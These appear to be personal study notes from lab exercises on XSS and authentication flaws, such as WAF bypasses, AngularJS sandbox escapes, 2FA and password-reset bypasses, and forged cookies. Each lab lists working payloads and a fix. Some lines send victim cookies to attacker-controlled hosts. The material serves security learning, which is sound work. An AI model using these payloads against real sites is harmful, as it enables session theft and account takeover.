encoding: angle brackets and quotes encoded — irrelevant
breakout: no — already inside expression context
detection: inject {{7*7}} — if page shows 49 = AngularJS evaluating expressions
payload: {{$on.constructor('alert(1)')()}}
note: looked at solution — AngularJS sandbox escape requires framework knowledge
why it exists: untrusted input evaluated as AngularJS expression
fix: never evaluate user input as framework expressions
attacker impact: executes arbitrary JavaScript in victim browser

key concept — template injection:
when framework evaluates user input as expressions
{{}} is AngularJS expression delimiter
$on.constructor accesses Function constructor to execute arbitrary JS
this is a sandbox escape technique specific to AngularJS

Lab 12 XSS — Reflected DOM XSS via eval() — DONE
type: reflected DOM XSS
source: window.location.search
sink: eval('var searchResultsObj = ' + this.responseText)
context: JavaScript string value inside JSON object
interpreter: JavaScript engine — eval()
encoding: server escapes " as \" and \ as \\
breakout: yes — use \ to escape the escape character before "
payload: \"};alert(1);//
reasoning:
  \ escapes the server's escape character
  " then terminates the JavaScript string
  }; closes the JSON object and statement
  alert(1); injects new JavaScript
  // comments out remainder
key insight: vulnerability in client-side JS logic, not HTML page
             inspect AJAX responses in Burp, not just page source
             eval() executes anything — never use it with untrusted data
why it exists: eval() used to process JSON instead of JSON.parse()
fix: replace eval() with JSON.parse() — parses without executing
attacker impact: executes arbitrary JavaScript in victim browser

Lab 13 XSS — Stored DOM XSS via broken escaping — DONE
type: stored DOM XSS
source: comment field
sink: innerHTML after escapeHTML() function
context: HTML context — innerHTML
interpreter: HTML parser
encoding: custom escapeHTML() replaces only FIRST < and >
           uses string replace not regex — only first occurrence affected
breakout: no — just bypass the broken sanitization
bypass technique: prepend <> to consume the escaping budget
                  real payload follows unescaped
payload: <><img src=x onerror=alert(1)>
code analysis:
  html.replace('<','&lt;') — replaces first < only
  html.replace('>','&gt;') — replaces first > only
  remaining tags left unescaped — browser executes them
why it exists: incorrect manual sanitization — string replace not global regex
fix: use /</g and />/g regex for global replacement
     better: use textContent instead of innerHTML
     better: use DOMPurify if HTML rendering required
attacker impact: fires for every visitor who views the comment

Lab 14 XSS — Reflected XSS with WAF bypass — DONE
type: reflected XSS
source: search parameter
sink: HTML response
context: HTML context
WAF: blocks most common tags and attributes
breakout: no — already in HTML context

WAF bypass methodology:
1. test common tags — identify which ones are blocked
2. use Burp Intruder to fuzz all HTML tags — find allowed ones
3. use Burp Intruder to fuzz all event handlers on allowed tag
4. identify event that fires without user interaction
5. engineer trigger mechanism if event needs external cause

allowed tag: <body>
allowed event: onresize
why onresize: fires when viewport/iframe dimensions change
              can be triggered programmatically without user interaction

trigger mechanism: iframe that changes its own width on load
outer exploit page forces resize of inner iframe
resize event fires inside iframe — onresize executes

final payload injected: <body onresize=print()>
URL encoded for search parameter:
%3Cbody%20onresize%3Dprint%28%29%3E

delivery exploit:
<iframe width="50px"
        onload="this.style.width='100px'"
        src="LAB-URL/?search=%3Cbody%20onresize%3Dprint%28%29%3E">
</iframe>

attack flow:
exploit server → iframe loads lab → width changes on load →
resize event fires → onresize=print() executes → lab solved

URL encoding reference:
< = %3C    > = %3E    space = %20
= = %3D    ( = %28    ) = %29

key lesson: WAF is not a fix for XSS — proper output encoding is
            WAFs block known patterns — creative combinations bypass them
            enumerate what is allowed, not just what is blocked

why it exists: WAF used as primary defense instead of output encoding
fix: context-aware output encoding — WAF as additional layer only
attacker impact: fires in victim browser without any interaction required

Lab 15 XSS — Reflected XSS with custom tags allowed — DONE
type: reflected XSS
source: search parameter
sink: HTML response
context: HTML context
WAF: blocks standard HTML tags — allows custom/unknown elements
breakout: no — inject directly as custom element

custom element technique:
<xss id=x onfocus=alert(document.cookie) tabindex=1>
tabindex=1 — makes element focusable
id=x — allows targeting via URL fragment #x
onfocus — fires when element receives focus

delivery: location redirect to lab URL with #x fragment
          #x causes browser to focus element with id=x
          onfocus fires automatically — no user interaction

exploit server payload:
<script>location = 'LAB_URL/?search=<xss id=x onfocus=alert(document.cookie) tabindex=1>#x';</script>

why iframe failed: application refused to load inside iframe
fix: use location redirect instead of iframe

key lesson: blacklists that block standard tags still allow custom elements
            browsers treat unknown elements as valid inline elements
            any element can have event handlers regardless of whether it is standard HTML

why it exists: blacklist-based WAF — no contextual output encoding
fix: encode all user input before inserting into HTML context

Lab 16 XSS — Reflected XSS via SVG animateTransform — DONE
type: reflected XSS
source: search parameter
sink: HTML/SVG response
context: HTML/SVG context
WAF: blocks common HTML tags and most event handlers
     allows SVG elements and some SVG-specific events
breakout: no — inject directly as SVG markup
interpreter: HTML parser then SVG parser

SVG attack chain:
SVG is markup not just images — SVG elements have attributes and events
animateTransform — SVG animation element — starts automatically on render
onbegin — fires when SVG animation begins — no user interaction needed

allowed elements: svg, circle, animateTransform
allowed event: onbegin

final payload:
<svg>
  <rect width="50" height="50">
    <animateTransform attributeName="transform" type="rotate"
      from="0" to="360" dur="2s" onbegin="alert(1)">
    </animateTransform>
  </rect>
</svg>

attack chain:
animateTransform starts automatically → onbegin fires → alert(1) executes

key lesson: SVG has its own events not in standard HTML event lists
            WAF enumeration should include SVG-specific elements and events
            attack surface is larger than just HTML tags

why it exists: blacklist missed SVG-specific attack surface
fix: contextual output encoding — allowlist SVG sanitizer if SVG required

Lab 17 XSS — Reflected XSS in canonical link tag — DONE
type: reflected XSS
source: test URL parameter
sink: href attribute of canonical link element
context: double-quoted HTML attribute value context
encoding: angle brackets encoded — attribute injection still possible
breakout: yes — escape href attribute with '
interpreter: HTML parser
note: only works in Chrome — Chrome-specific behavior

canonical link tag context:
<link rel="canonical" href="https://site.com/?USER_INPUT">
angle brackets blocked — cannot inject new elements
but quotation marks not blocked — attribute injection possible

accesskey technique:
accesskey attribute associates element with keyboard shortcut
inject accesskey + onclick into the existing link element
simulated user activates keyboard shortcut → onclick fires

payload: ?'accesskey='x'onclick='alert(1)'
result in HTML: href="..." accesskey='x' onclick='alert(1)'

attack chain:
attribute injection → accesskey=x → keyboard shortcut pressed → onclick → alert(1)

key lessons:
encoding angle brackets does not prevent attribute injection
always check if quotation marks are also encoded
accesskey works on any HTML element including link
onclick on link fires when element is activated via accesskey
check lab notes for browser restrictions — some techniques are browser-specific

why it exists: quotes not encoded — attribute context breakout possible
fix: encode quotes alongside angle brackets in attribute context

Lab 18 XSS — Reflected XSS — JS string with ' and \ escaped — DONE
type: reflected XSS
source: search parameter
sink: var searchTerms = 'USER_INPUT'
context: JavaScript string inside script tag
encoding: ' escaped, \ escaped, angle brackets ALLOWED
key insight: when JS string is locked down — attack the HTML layer instead
             close the script tag, open a new one
payload: </script><script>alert(1)</script>
reasoning: HTML parser sees </script> and closes the script block
           new <script> tag opens fresh JS context
           no need to break out of the string at all
why it exists: angle brackets not encoded inside script context
fix: encode < and > inside script context, use JSON encoding for data

Lab 19 XSS — Reflected XSS — JS string with angle brackets encoded and ' escaped — DONE
type: reflected XSS
source: search parameter
sink: var searchTerms = 'USER_INPUT'
context: JavaScript string inside script tag
encoding: < > " encoded, ' escaped, \ ALLOWED
key insight: backslash neutralizes the escape before the single quote
payload: \';alert(1);//
reasoning:
  server escapes ' to \'
  injecting \ before ' makes it \\' — backslash is escaped, quote is free
  ' then closes the JS string
  ; terminates statement
  alert(1); injects code
  // comments remainder
why it exists: backslash not escaped — escaping mechanism manipulated
fix: escape both ' and \ — neither should pass through raw

Lab 20 XSS — Stored XSS into onclick via HTML entity encoding — DONE
type: stored XSS
source: comment author website field
sink: onclick event handler — single-quoted JS string inside href
context: single-quoted JavaScript string inside HTML attribute onclick
encoding: < > " encoded, ' escaped, \ escaped
key insight: HTML entities are decoded by HTML parser BEFORE JS executes
             ' is escaped but &#x27; passes through and is decoded to ' at runtime
payload: &#x27;);alert(1);//
reasoning:
  &#x27; is HTML entity for '
  HTML parser decodes it to ' before onclick JS is interpreted
  ' closes the JS string
  ); closes the function call
  alert(1); injects code
  // comments remainder
two-parser bypass: HTML parser decodes entity → JS parser sees raw '
why it exists: JS escaping applied but HTML entity encoding not considered
fix: apply both JS escaping AND HTML encoding — understand parser order

Lab 21 XSS — Reflected XSS into template literal — DONE
type: reflected XSS
source: search parameter
sink: var message = backtick 0 search results for '${USER_INPUT}' backtick
context: JavaScript template literal
encoding: < > ' " \ backtick all Unicode-escaped
breakout: no — already inside expression interpolation context
key insight: template literals evaluate ${...} as JS expressions
             no escaping needed — just inject inside ${}
payload: ${alert(1)}
analogy: same as Python f-strings — ${} evaluates JavaScript
reasoning: ${} creates an expression slot inside the template literal
           injecting alert(1) inside ${} executes it directly
why it exists: untrusted input inside template literal — ${} not escaped
fix: never place untrusted input inside template literals
     use safe serialization — JSON.stringify before embedding

template literal syntax:
backtick string backtick — uses backticks not quotes
${expression} — evaluates any JS expression inline
similar to Python f-strings: f"{variable}"

XSS cookie stealing concept:
<script>fetch('https://attacker.com?c='+document.cookie)</script>
stored in comment → fires for every visitor → cookies sent to attacker
cookies contain session tokens → attacker logs in as victim

XSS credential stealing concept:
inject fake login form via XSS
victim types credentials into attacker-controlled form
credentials sent to attacker server via fetch()
requires: external server to receive data (Burp Collaborator, webhook.site, VPS)

Labs 22-23: watched only — require Burp Collaborator (Pro feature)
concept understood — will practice in real bug bounty with own server

Lab 24 XSS — Exploiting XSS to bypass CSRF defenses — DONE (tutorial)
concept: XSS on same origin can read CSRF tokens from the DOM
         CSRF protection becomes useless when XSS exists on the same site
attack chain:
  stored XSS fires in victim browser
  → JavaScript reads CSRF token from page DOM
  → fetch() sends forged request with stolen token
  → server accepts it because token is valid
  → victim's email changed

key lesson: XSS + CSRF = complete account takeover
            fixing XSS automatically fixes CSRF bypass
            CSRF protection only works when attacker cannot read page content
            
Lab 25 XSS — AngularJS sandbox escape without strings — WATCHED ONLY
concept: AngularJS sandbox restricts which JS expressions can execute
         bypass requires using AngularJS internals without $eval or strings
         uses constructor chains and array methods to reach Function()
real bug bounty approach:
  identify AngularJS version
  search HackTricks → AngularJS sandbox escape
  try known payloads for that version
  adapt based on what is filtered
resources:
  HackTricks: AngularJS sandbox escape
  PayloadsAllTheThings: XSS injection
key lesson: framework-specific attacks require framework knowledge
            look up known techniques — do not reinvent from scratch
            
Lab 26 XSS — AngularJS sandbox escape + CSP bypass — WATCHED ONLY
type: reflected XSS
source: search parameter
context: AngularJS expression context inside CSP-protected page
WAF/protection: CSP blocks inline scripts and external resources
                AngularJS sandbox restricts expression evaluation

two layers of protection:
layer 1: CSP — prevents inline script execution and external resource loading
layer 2: AngularJS sandbox — restricts which expressions can execute

why this is expert level:
requires knowing AngularJS internals deeply
requires understanding CSP directives and finding allowed bypass paths
combines two separate bypass techniques simultaneously

concept understood from video:
CSP bypass uses AngularJS itself as an allowed script source
since AngularJS is whitelisted by CSP, its expression evaluator runs
sandbox escape uses constructor chains to reach Function() constructor
Function() can execute arbitrary JavaScript even inside the sandbox

real bug bounty approach:
identify AngularJS version on target
search HackTricks — AngularJS sandbox escape payloads by version
check CSP header — identify what is whitelisted
look for whitelisted scripts that can be abused as gadgets

key lesson:
CSP is only as strong as what it whitelists
if a whitelisted script has dangerous evaluation behavior
that script becomes the bypass vector
AngularJS is a known CSP bypass gadget when whitelisted

resources:
HackTricks: AngularJS sandbox escape
PortSwigger: CSP bypass techniques
PayloadsAllTheThings: XSS CSP bypass

fix: do not whitelist AngularJS in CSP if possible
     use strict-dynamic CSP directive
     upgrade or remove AngularJS from production applications
  
Lab 27 XSS — Reflected XSS with event handlers and href blocked — DONE
type: reflected XSS
source: search parameter
sink: HTML/SVG context
context: SVG context
WAF: event handlers blocked, a href blocked
     allowed: svg, a, animate elements
breakout: no

SVG animate attribute modification technique:
animate element can modify attributes of other SVG elements
used to set href on <a> element to javascript: URL
avoids needing event handlers entirely

payload:
<svg>
  <a>
    <text x="10" y="30">Click me</text>
    <animate attributeName="href" values="javascript:alert(1)">
    </animate>
  </a>
</svg>

attack chain:
reflected input → svg → animate modifies a href →
href becomes javascript:alert(1) → user clicks → alert fires

key lessons:
blocking on* events does not prevent all XSS
SVG animate can modify element attributes dynamically
attack delivery and execution can be separate mechanisms
enumeration of allowed attributes is as important as allowed tags

why it exists: SVG animation functionality not considered in WAF rules
fix: contextual output encoding — allowlist SVG sanitizer 

Lab 28 XSS — Reflected XSS in JavaScript URL with blocked characters — WATCHED ONLY
type: reflected XSS
source: search parameter
context: JavaScript URL context
protection: certain characters blocked to prevent XSS
concept: input reflected inside a javascript: URL
         blocked characters force use of alternative JS syntax
         throw statement can be used with onerror handler
         allows calling alert with a string argument without parentheses containing blocked chars
key technique: javascript:throw/onerror combination to bypass character filtering
real bug bounty: search for javascript: URL reflection points
                 enumerate which characters are blocked
                 use HackTricks JS URL bypass payloads
why it exists: character blacklist instead of proper URL scheme validation
fix: validate URL schemes — only allow http: and https:

Lab 29 XSS — Reflected XSS protected by strict CSP with dangling markup — WATCHED ONLY
type: XSS / form hijacking
source: reflected input
context: HTML context with strict CSP
protection: strict CSP prevents script execution and external resource loading
concept: dangling markup attack
         when script execution is blocked by CSP
         inject unclosed HTML tags to capture page content
         dangling img tag with src pointing to attacker server
         browser completes the tag by consuming subsequent page HTML
         CSRF token gets sent to attacker as part of the URL
requires: Burp Collaborator to receive exfiltrated data
attack chain:
  inject unclosed tag → browser captures CSRF token in URL →
  sends it to attacker server → attacker uses token to change victim email
key lesson: CSP that blocks scripts does not prevent all data exfiltration
            dangling markup works even when JavaScript is fully blocked
why it exists: CSP not strict enough to prevent all injection attacks
fix: use strict CSP with nonces, sanitize all reflected input

Lab 30 XSS — Reflected XSS protected by CSP with CSP bypass — WATCHED ONLY
type: reflected XSS
source: reflected input
context: CSP-protected page
protection: CSP restricts script execution
concept: CSP bypass using script-src with JSONP or trusted endpoints
         some CSP policies whitelist domains that serve user-controlled content
         attacker finds a whitelisted endpoint that reflects their input
         uses that endpoint as a script source to execute arbitrary JS
note: intended solution only works in Chrome
requires: identifying a whitelisted domain with a JSONP or open redirect endpoint
key lesson: CSP is only as strong as what it whitelists
            any whitelisted domain with dangerous behavior breaks CSP
real bug bounty: check CSP header for whitelisted domains
                 test each whitelisted domain for JSONP endpoints
                 search: site:whitelisted-domain.com jsonp callback
why it exists: CSP whitelist includes domains with exploitable endpoints
fix: use strict-dynamic CSP with nonces instead of domain whitelists                            
  
     
======================================================
WEB APP SECURITY — AUTHENTICATION VULNERABILITIES
======================================================

What Authentication is: identifies the user and confirms they are who they say they are
Authentication vs Authorization:
  Authentication = "who are you?" — proving identity (login)
  Authorization = "what are you allowed to do?" — permissions after login
  these chain together — broken auth gets you IN as someone, broken authorization
  lets you do things you shouldn't once you're in

Authentication vulnerabilities — common causes:
weak password requirements
improper restriction of authentication attempts
verbose error messages
vulnerable transmission of credentials
insecure forgot password functionality
defects in multistage login mechanisms
insecure storage of credentials

Impact: unauthorized access to the app — confidentiality, integrity, availability

Core technique across this whole category: response diffing
  not a single payload like SQLi/XSS — look for a BEHAVIORAL DIFFERENCE across
  many attempts (response length, status code, timing, text)
  Burp Intruder = primary tool for this category

Ways an app leaks valid usernames without meaning to:
  different error message text ("Invalid username" vs "Invalid password")
  same message, different status code (200 vs 302, 200 vs 404)
  same message, different response TIME (password hash only runs if username is valid)
  same message, subtle formatting/length difference

Username enumeration + brute-force = same technique, two stages:
  stage 1: fixed wrong password, vary username, diff responses -> find valid username
  stage 2: fixed valid username, vary password, diff responses -> find valid password
  
Lab 1 — Username enumeration via different responses — DONE
method: sent login request to Intruder, ran candidate username list with fixed
        wrong password
finding: all response lengths equal except one outlier -> confirmed valid username
username found: access
repeated same technique: fixed username=access, varied password via Intruder
password found: mobilemail
why it works: app returns a differently-sized response for valid vs invalid
              username, even though the displayed error text may look the same
fix: return identical response (length, status, timing) regardless of whether
     username or password was wrong  
  
Lab 2 — 2FA simple bypass — DONE
credentials: wiener:peter (own account) / target: carlos's account
mechanism: two chained bugs, not one
  bug 1 - session pre-authenticates after password check, BEFORE 2FA verification
          (2FA treated as an extra page, not an authorization gate)
  bug 2 - /my-account trusts client-supplied id param with no ownership check
method: intercepted 2FA step request, changed /login2 -> /my-account?id=carlos
        skipped 2FA code entirely, landed directly on target account page
why it exists: server never re-validates that 2FA was completed before granting
               access; server never validates id param against session owner
fix: server-side session state must require 2FA-complete flag before allowing
     /my-account access; id must be derived from session, not trusted from request
attacker impact: full account takeover without ever knowing the 2FA code
note: this is a broken access control bug wearing a 2FA costume — preview of
      the IDOR module coming up after Auth
      
Lab 3 — Password reset broken logic — DONE
credentials: wiener:peter (used to generate a legitimate token)
target: carlos's account

mechanism: token and username are meant to be a matched pair (token issued
           FOR a specific user), but server validates them independently
  - triggered password reset for own account (wiener) -> got valid
    temp-forgot-password-token in the reset link
  - intercepted the POST that submits the new password
  - kept wiener's valid token, changed username field to carlos
  - server accepted it: checked "is token valid" but never checked
    "does this token belong to THIS username"

method: forgot-password flow as wiener -> intercept POST -> swap username
        param to carlos, token unchanged -> password set for carlos's account

why it exists: token validity and user identity binding are checked as two
               separate, unrelated conditions instead of one combined check

fix: server must verify token was issued FOR the exact username in the
     request — reject if token/username pair don't match, not just if
     token is expired/malformed

attacker impact: full account takeover of ANY user by triggering your own
                 reset flow and swapping the username field

pattern match: same root cause as Lab 2 — a value meant to be bound to a
               specific user isn't actually validated against that user
               server-side        
 
Lab 4 — Username enumeration via subtly different responses — DONE
method: sent login request to Intruder, ran candidate username list with
        fixed wrong password
finding: response length varied, status code same for all
         rendered a response and found the message: "Invalid username or password."
         found that valid usernames instead return: "Invalid password."
         these two messages are what create the length difference
note: wanted to filter directly on this message text, but Grep-Match/filter
      by response content is a Pro feature — identified the valid username
      by manually checking response text instead
repeated same approach for password stage once username was confirmed

why it exists: server reveals username validity through message wording
               ("Invalid password." only shown when username exists)
fix: return the exact same message text regardless of whether username
     or password was the incorrect field
pattern match: same category as Lab 1 — response diffing to detect username
               validity — Lab 4 requires reading actual message text instead
               of one obvious length outlier
          
Lab 5 — Username enumeration via response timing — DONE
credentials: wiener:peter (given) / target found: austin

mechanism 1 - IP rate-limit bypass via X-Forwarded-For:
  app trusts client-supplied X-Forwarded-For header as the real client IP
  for rate-limiting decisions — attacker controls this header directly
  used Burp Intruder PITCHFORK attack: paired username list with a list of
  fake IPs (one unique IP per attempt) so rate limit never accumulates
  against any single tracked value
  why pitchfork not cluster bomb: pitchfork pairs payload sets 1-to-1
  (username #1 with IP #1, username #2 with IP #2) — one clean IP per
  username attempt, testing each username exactly once

mechanism 2 - timing side-channel:
  server does MORE WORK (real password hash comparison) only when the
  username is valid; invalid usernames short-circuit instantly with no
  hash check — this time difference is measurable across many requests
  finding: "austin" consistently slower response time than all other
  candidates -> confirmed valid username
  repeated same pitchfork technique for password stage -> found via
  status code 302 (redirect = success) vs 200 (failure) for all others
  password found: 1234567890

why it exists: (1) rate limiting keyed on a client-controlled header
               (2) authentication logic does variable-time work depending
               on whether username exists
fix: (1) never trust X-Forwarded-For for security decisions — use the
     actual TCP connection source IP, or only trust X-Forwarded-For from
     a verified/trusted proxy
     (2) perform constant-time operations regardless of username validity
     (e.g. always run a dummy hash comparison even for nonexistent users)
attacker impact: full username enumeration + credential brute force despite
                 rate limiting being in place
pattern match: rate-limit bypass = trust boundary violation (same family as
               Lab 3's token/username binding failure — app trusts a
               client-supplied value it should verify or ignore)    

Lab 6 — Broken brute-force protection, IP block — DONE
credentials: wiener:peter (valid, own account) / target: carlos

mechanism: logic flaw in lockout counter RESET, not the lockout itself
  X-Forwarded-For spoofing tested first — FAILED — indicates this app's
  lockout is NOT tracked by IP (different mechanism than Lab 5)
  actual flaw: a SUCCESSFUL login resets the failed-attempt counter,
  but the reset is not scoped to the account being attacked — any
  successful login anywhere resets the shared/global counter

method: interleave a real valid login between failed guesses to reset
        the counter before hitting the lockout threshold
  carlos:guess1  (fail 1)
  carlos:guess2  (fail 2)
  wiener:peter   (success -> resets counter to 0)
  carlos:guess3  (fail 1 again, never reaches lockout)
  repeat pattern via Intruder until carlos's password found
password found: maggie

why it exists: counter reset condition checks "was ANY login successful"
               instead of "was A LOGIN FOR THIS SPECIFIC ACCOUNT successful"
fix: scope the failed-attempt counter reset to the same account -- a
     successful login for account X must never reset the fail-count for
     account Y

pattern match: third distinct auth bug category —
  Labs 1/4 = response differencing (what server reveals)
  Lab 5    = trust boundary violation (what server trusts, e.g. X-Forwarded-For)
  Lab 6    = stateful logic flaw (order/pattern of requests exploiting reset condition)
  
Lab 7 — Username enumeration via account lock — DONE

mechanism, stage 1 - username enumeration via lockout message:
  hit each candidate username 5x with a wrong password
  invalid usernames -> always "Invalid username or password."
  valid usernames -> after 5 attempts, message changes to "you're blocked"
  (no real account behind invalid usernames, so nothing ever locks)

mechanism, stage 2 - lockout does not block the CORRECT password:
  once account shows "blocked," further WRONG passwords are correctly
  rejected as blocked — the lock is real and functions for bad guesses
  BUT sending the CORRECT password still logs you in, even while the
  account is in a locked state
  brute-forced password against the locked account via Sniper attack,
  correct password succeeded and bypassed the lock

why it exists: the lockout check only triggers on/enforces against wrong
               passwords — the correct-password path never checks lock
               state at all, so a right answer skips the lock entirely
fix: lock state must be checked BEFORE any password comparison happens —
     reject the login attempt outright once locked, regardless of whether
     the submitted password is right or wrong

pattern match: NOT the same bug as Lab 6
  Lab 6 = counter reset scoped incorrectly (wrong condition clears it)
  Lab 7 = lock enforcement is asymmetric — blocks wrong passwords,
          but correct password bypasses the lock check entirely
    
Lab 8 — 2FA broken logic — WATCHED (not completed hands-on, time constraint on 10k requests)
credentials: wiener:peter / target: carlos

mechanism: brute-force protection is tied to a cookie that isn't required
  GET /login2 sends: Cookie: verify=wiener; session=<session_id>
  verify=<username> tells server WHOSE 2fa code to check — attacker controlled,
  no binding to prove it matches the actual logged-in session
  session cookie is what the server uses to COUNT failed attempts and lock out
  removing the session cookie entirely: server still processes the request,
  but has nothing to attach a failed-attempt counter to -> NO rate limit at all

exploit path:
  1. change verify=wiener -> verify=carlos
  2. strip session cookie from the request completely
  3. brute-force mfa-code 0000-9999 via Intruder (no lockout since no session)
  4. correct code returns a response containing a valid session cookie for carlos
  5. swap that cookie into browser -> logged in as carlos

why it exists: anti-brute-force protection is optional infrastructure (tied to
               session) rather than mandatory server-side enforcement — an
               attacker can simply opt out of being rate-limited
fix: rate-limit/lockout must be enforced independent of whether a session
     cookie is present — track by IP+account or require session unconditionally
     verify cookie must be cryptographically bound to the authenticated session,
     not just an arbitrary trusted parameter

tooling note: Community Intruder is single-threaded/rate-limited — 10,000
              requests (full 4-digit space) is impractically slow
              Turbo Intruder (free BApp Store extension) is built exactly for
              this — high-volume brute force via concurrent Python-driven
              requests — this is PortSwigger's own recommended tool for this lab

pattern match: 4th distinct auth bug category —
  Labs 1/4 = response differencing
  Lab 5    = trust boundary violation (X-Forwarded-For)
  Lab 6    = stateful logic flaw (counter reset scope)
  Lab 7    = asymmetric enforcement (correct answer bypasses lock)
  Lab 8    = security control is opt-in, not enforced (missing session = no protection)
todo: install Turbo Intruder, revisit this lab hands-on when time allows
  
Lab 9 — Brute-forcing a stay-logged-in cookie — DONE
credentials: wiener:peter / target: carlos

mechanism, discovery phase:
  logged in as wiener, captured Set-Cookie: stay-logged-in=<base64 string>
  base64-decoded it -> wiener:51dc30ddc473d43a6011e9ebba6ca770
  looked up the hash on crackstation -> confirmed it's MD5 of "peter"
  reverse-engineered format: stay-logged-in = base64("username:MD5(password)")

mechanism, exploit phase:
  NOT brute-forcing the raw cookie string directly (infeasible keyspace)
  instead: CONSTRUCT a candidate cookie per wordlist password —
    MD5-hash each candidate password, format as "carlos:<hash>", base64-encode
  send each constructed cookie as the stay-logged-in value via Intruder
  correct one returns 200 / logs you in as carlos

second bug found: stay-logged-in cookie alone creates a valid session with
  NO prior session required at all (empty session cookie still worked) —
  same "protection requires a session that isn't mandatory" pattern as Lab 8,
  but here it bypasses the entire login step, not just a lockout counter

carlos's password found: 1qaz2wsx

why it exists: server trusts a client-suppliable value (username:hash(password))
               as sufficient identity proof, with no server-side secret
               (no salt, no HMAC/signing key) making it unforgeable —
               anyone who can compute MD5 can construct a valid-looking cookie
               for ANY username, given the right password
fix: never derive a persistent-auth token from a reversible/guessable
     transform of the password alone — sign the token server-side with a
     secret key (HMAC), and/or use a random unguessable token stored
     server-side (session-token style) instead of an encoded credential

pattern match: 5th distinct auth bug category —
  Labs 1/4 = response differencing
  Lab 5    = trust boundary violation (X-Forwarded-For)
  Lab 6    = stateful logic flaw (counter reset scope)
  Lab 7    = asymmetric enforcement (correct answer bypasses lock)
  Lab 8    = security control is opt-in (missing session = no protection)
  Lab 9    = forgeable token — known algorithm + no server-side secret
             lets attacker CONSTRUCT valid credentials instead of guessing them

Lab 10 — Offline password cracking (XSS + cookie cracking chain) — DONE
credentials: wiener:peter / target: carlos

mechanism: chains two separate vulnerability classes together
  1. stored XSS in comment functionality (confirmed with <b>test</b> first,
     then real payload) to exfiltrate carlos's stay-logged-in cookie to
     an attacker-controlled exploit server — fires automatically for
     anyone viewing the comment, no click needed from victim
     payload: <script>document.location='https://SERVER/exploit?c='
     +document.cookie</script>
  2. same cookie-cracking technique as Lab 9: base64-decode stay-logged-in
     -> username:MD5(password) -> crack hash via crackstation
     carlos:26323c16d5f4dabff3bb136f2460a943 -> MD5 -> "onceuponatime"

method: posted XSS payload as a comment -> waited/checked exploit server log
        -> captured carlos's stay-logged-in cookie from the GET request log
        -> decoded, cracked hash, logged in as carlos, deleted account

why it exists: (1) stored XSS = unsanitized user input rendered as executable
               HTML/JS for other viewers (2) same weak cookie format as
               Lab 9 — MD5(password) with no server-side secret, crackable
               once obtained
fix: sanitize/encode all user-supplied comment content before rendering
     (XSS fix) AND stop deriving auth tokens from a bare hash of the
     password (Lab 9's fix — HMAC with server-side secret instead)

pattern match: real-world lesson — vulnerabilities chain. XSS alone gives you
               a cookie; Lab 9's weak cookie design alone requires you to
               already have a cookie to crack. Combined: XSS delivers a
               cookie you didn't have, weak hashing makes that cookie
               crackable into a real password — full account takeover
               from two only-moderately-severe bugs individually
                            
Lab 11 — Password reset poisoning via middleware — DONE
credentials: wiener:peter / target: carlos

mechanism: app trusts X-Forwarded-Host header when constructing the domain
  for password reset links, instead of only trusting the real Host header
  or a hardcoded app domain

exploit path:
  1. POST /forgot-password for username=carlos
  2. added header: X-Forwarded-Host: <attacker exploit-server domain>
  3. server generated a REAL valid reset token for carlos's account, but
     built the reset link using the attacker's domain
  4. token became observable via attacker's exploit server access logs
     (app attempted to "deliver" the poisoned link, request logged there)
  5. took the leaked temp-forgot-password-token, submitted it directly:
     POST /forgot-password?temp-forgot-password-token=<token>
     body: new-password-1=carlos&new-password-2=carlos
  6. logged in as carlos:carlos

why it exists: password reset link generation trusts a client-controlled
               header (X-Forwarded-Host) to build a domain, instead of
               using a fixed, server-controlled base URL
fix: never construct security-sensitive URLs (reset links, email links)
     from client-supplied headers — use a hardcoded/whitelisted domain
     configured server-side

pattern match: same root cause family as Lab 5 (X-Forwarded-For rate-limit
               bypass) — X-Forwarded-* headers are client-controlled and
               meant for legitimate reverse-proxy setups, but apps often
               trust them without verifying the request actually came
               through a trusted proxy
               general rule: any X-Forwarded-* header is worth testing
               for trust issues on sight
  
Lab 12 — Password brute-force via password change — DONE
credentials: wiener:peter / target: carlos

mechanism: change-password endpoint validates current-password against
  whatever username is submitted in the request body — never checks that
  username matches the actual authenticated session (wiener)

discovery:
  username=wiener&current-password=peter (correct)   -> "New passwords do not match"
  username=wiener&current-password=wrong (incorrect) -> "Current password is incorrect"
  these two distinct messages = working oracle for "is this password correct
  for this username" — same response-differencing family as Lab 1

exploit: swap username to carlos while keeping the message-differencing
  attack the same:
  username=carlos&current-password=<guess>&new-password-1=x&new-password-2=x
  sent to Intruder with candidate password list
  "New passwords do not match" response = correct current-password guess
  found: carlos:mustang

why it exists: same root pattern as Labs 2 and 3 — server trusts a
               client-supplied username field instead of deriving identity
               from the authenticated session; here it's on a WRITE
               endpoint, not just a read/access endpoint
fix: change-password must operate ONLY on the account tied to the current
     session — ignore/reject any client-supplied username field entirely

pattern match: 6th instance of the identity-binding failure family —
  Lab 2  = session pre-auth + trusted id param (2FA bypass)
  Lab 3  = token not bound to username (password reset)
  Lab 12 = current-password check not bound to authenticated session
  broader lesson: this bug class isn't limited to "read" endpoints (IDOR-style)
  — it applies to ANY endpoint that takes a username/id param instead of
  deriving identity from session, including write/mutation endpoints
  
Lab 13 — Broken brute-force protection, multiple credentials per request — DONE
target: carlos, no known password given

mechanism: JSON parameter type confusion / array injection
  normal request: {"username":"carlos","password":"guess"}
  backend JSON parser accepts an ARRAY for password field instead of
  rejecting non-string types outright:
  {"username":"carlos","password":["guess1","guess2",...,"correct_pw"]}
  auth logic iterates the array, checks EACH value against stored hash,
  logs in successfully if ANY element matches

why brute-force protection fails: rate limiting/lockout counts REQUESTS,
  not individual password comparisons — one request containing the ENTIRE
  candidate wordlist as an array = one counter increment, unlimited guesses
  hidden inside a single request

method: sent one POST /login with password as a JSON array of the full
  candidate password list -> got 302 Found + valid session cookie directly
  (no need for Intruder at all — one request solved it)
  copied session cookie value into browser devtools (Application > Cookies)
  -> replaced session value -> loaded /my-account -> logged in as carlos

why it exists: (1) JSON parser too permissive — accepts array where a single
               string is expected (2) auth logic naively iterates instead
               of rejecting non-string input (3) brute-force counter tracks
               requests, not comparisons — trivially bypassed by batching
fix: strictly validate expected type for each JSON field (reject non-string
     password), and rate-limit based on number of credential comparisons
     attempted, not just number of HTTP requests received

pattern match: 7th and NEWEST distinct category — different from all prior
  labs because it exploits INPUT PARSING/type handling, not authentication
  logic itself. Labs 1-12 all assumed correct type handling and attacked
  decision logic; this lab shows the parser accepting a wrong type at all
  is itself the vulnerability, independent of how sound the auth logic is
  otherwise
  general technique to remember: try sending arrays/objects in place of
  expected scalar values on any JSON API — a real, named technique class
  (HTTP parameter pollution equivalent for JSON APIs)

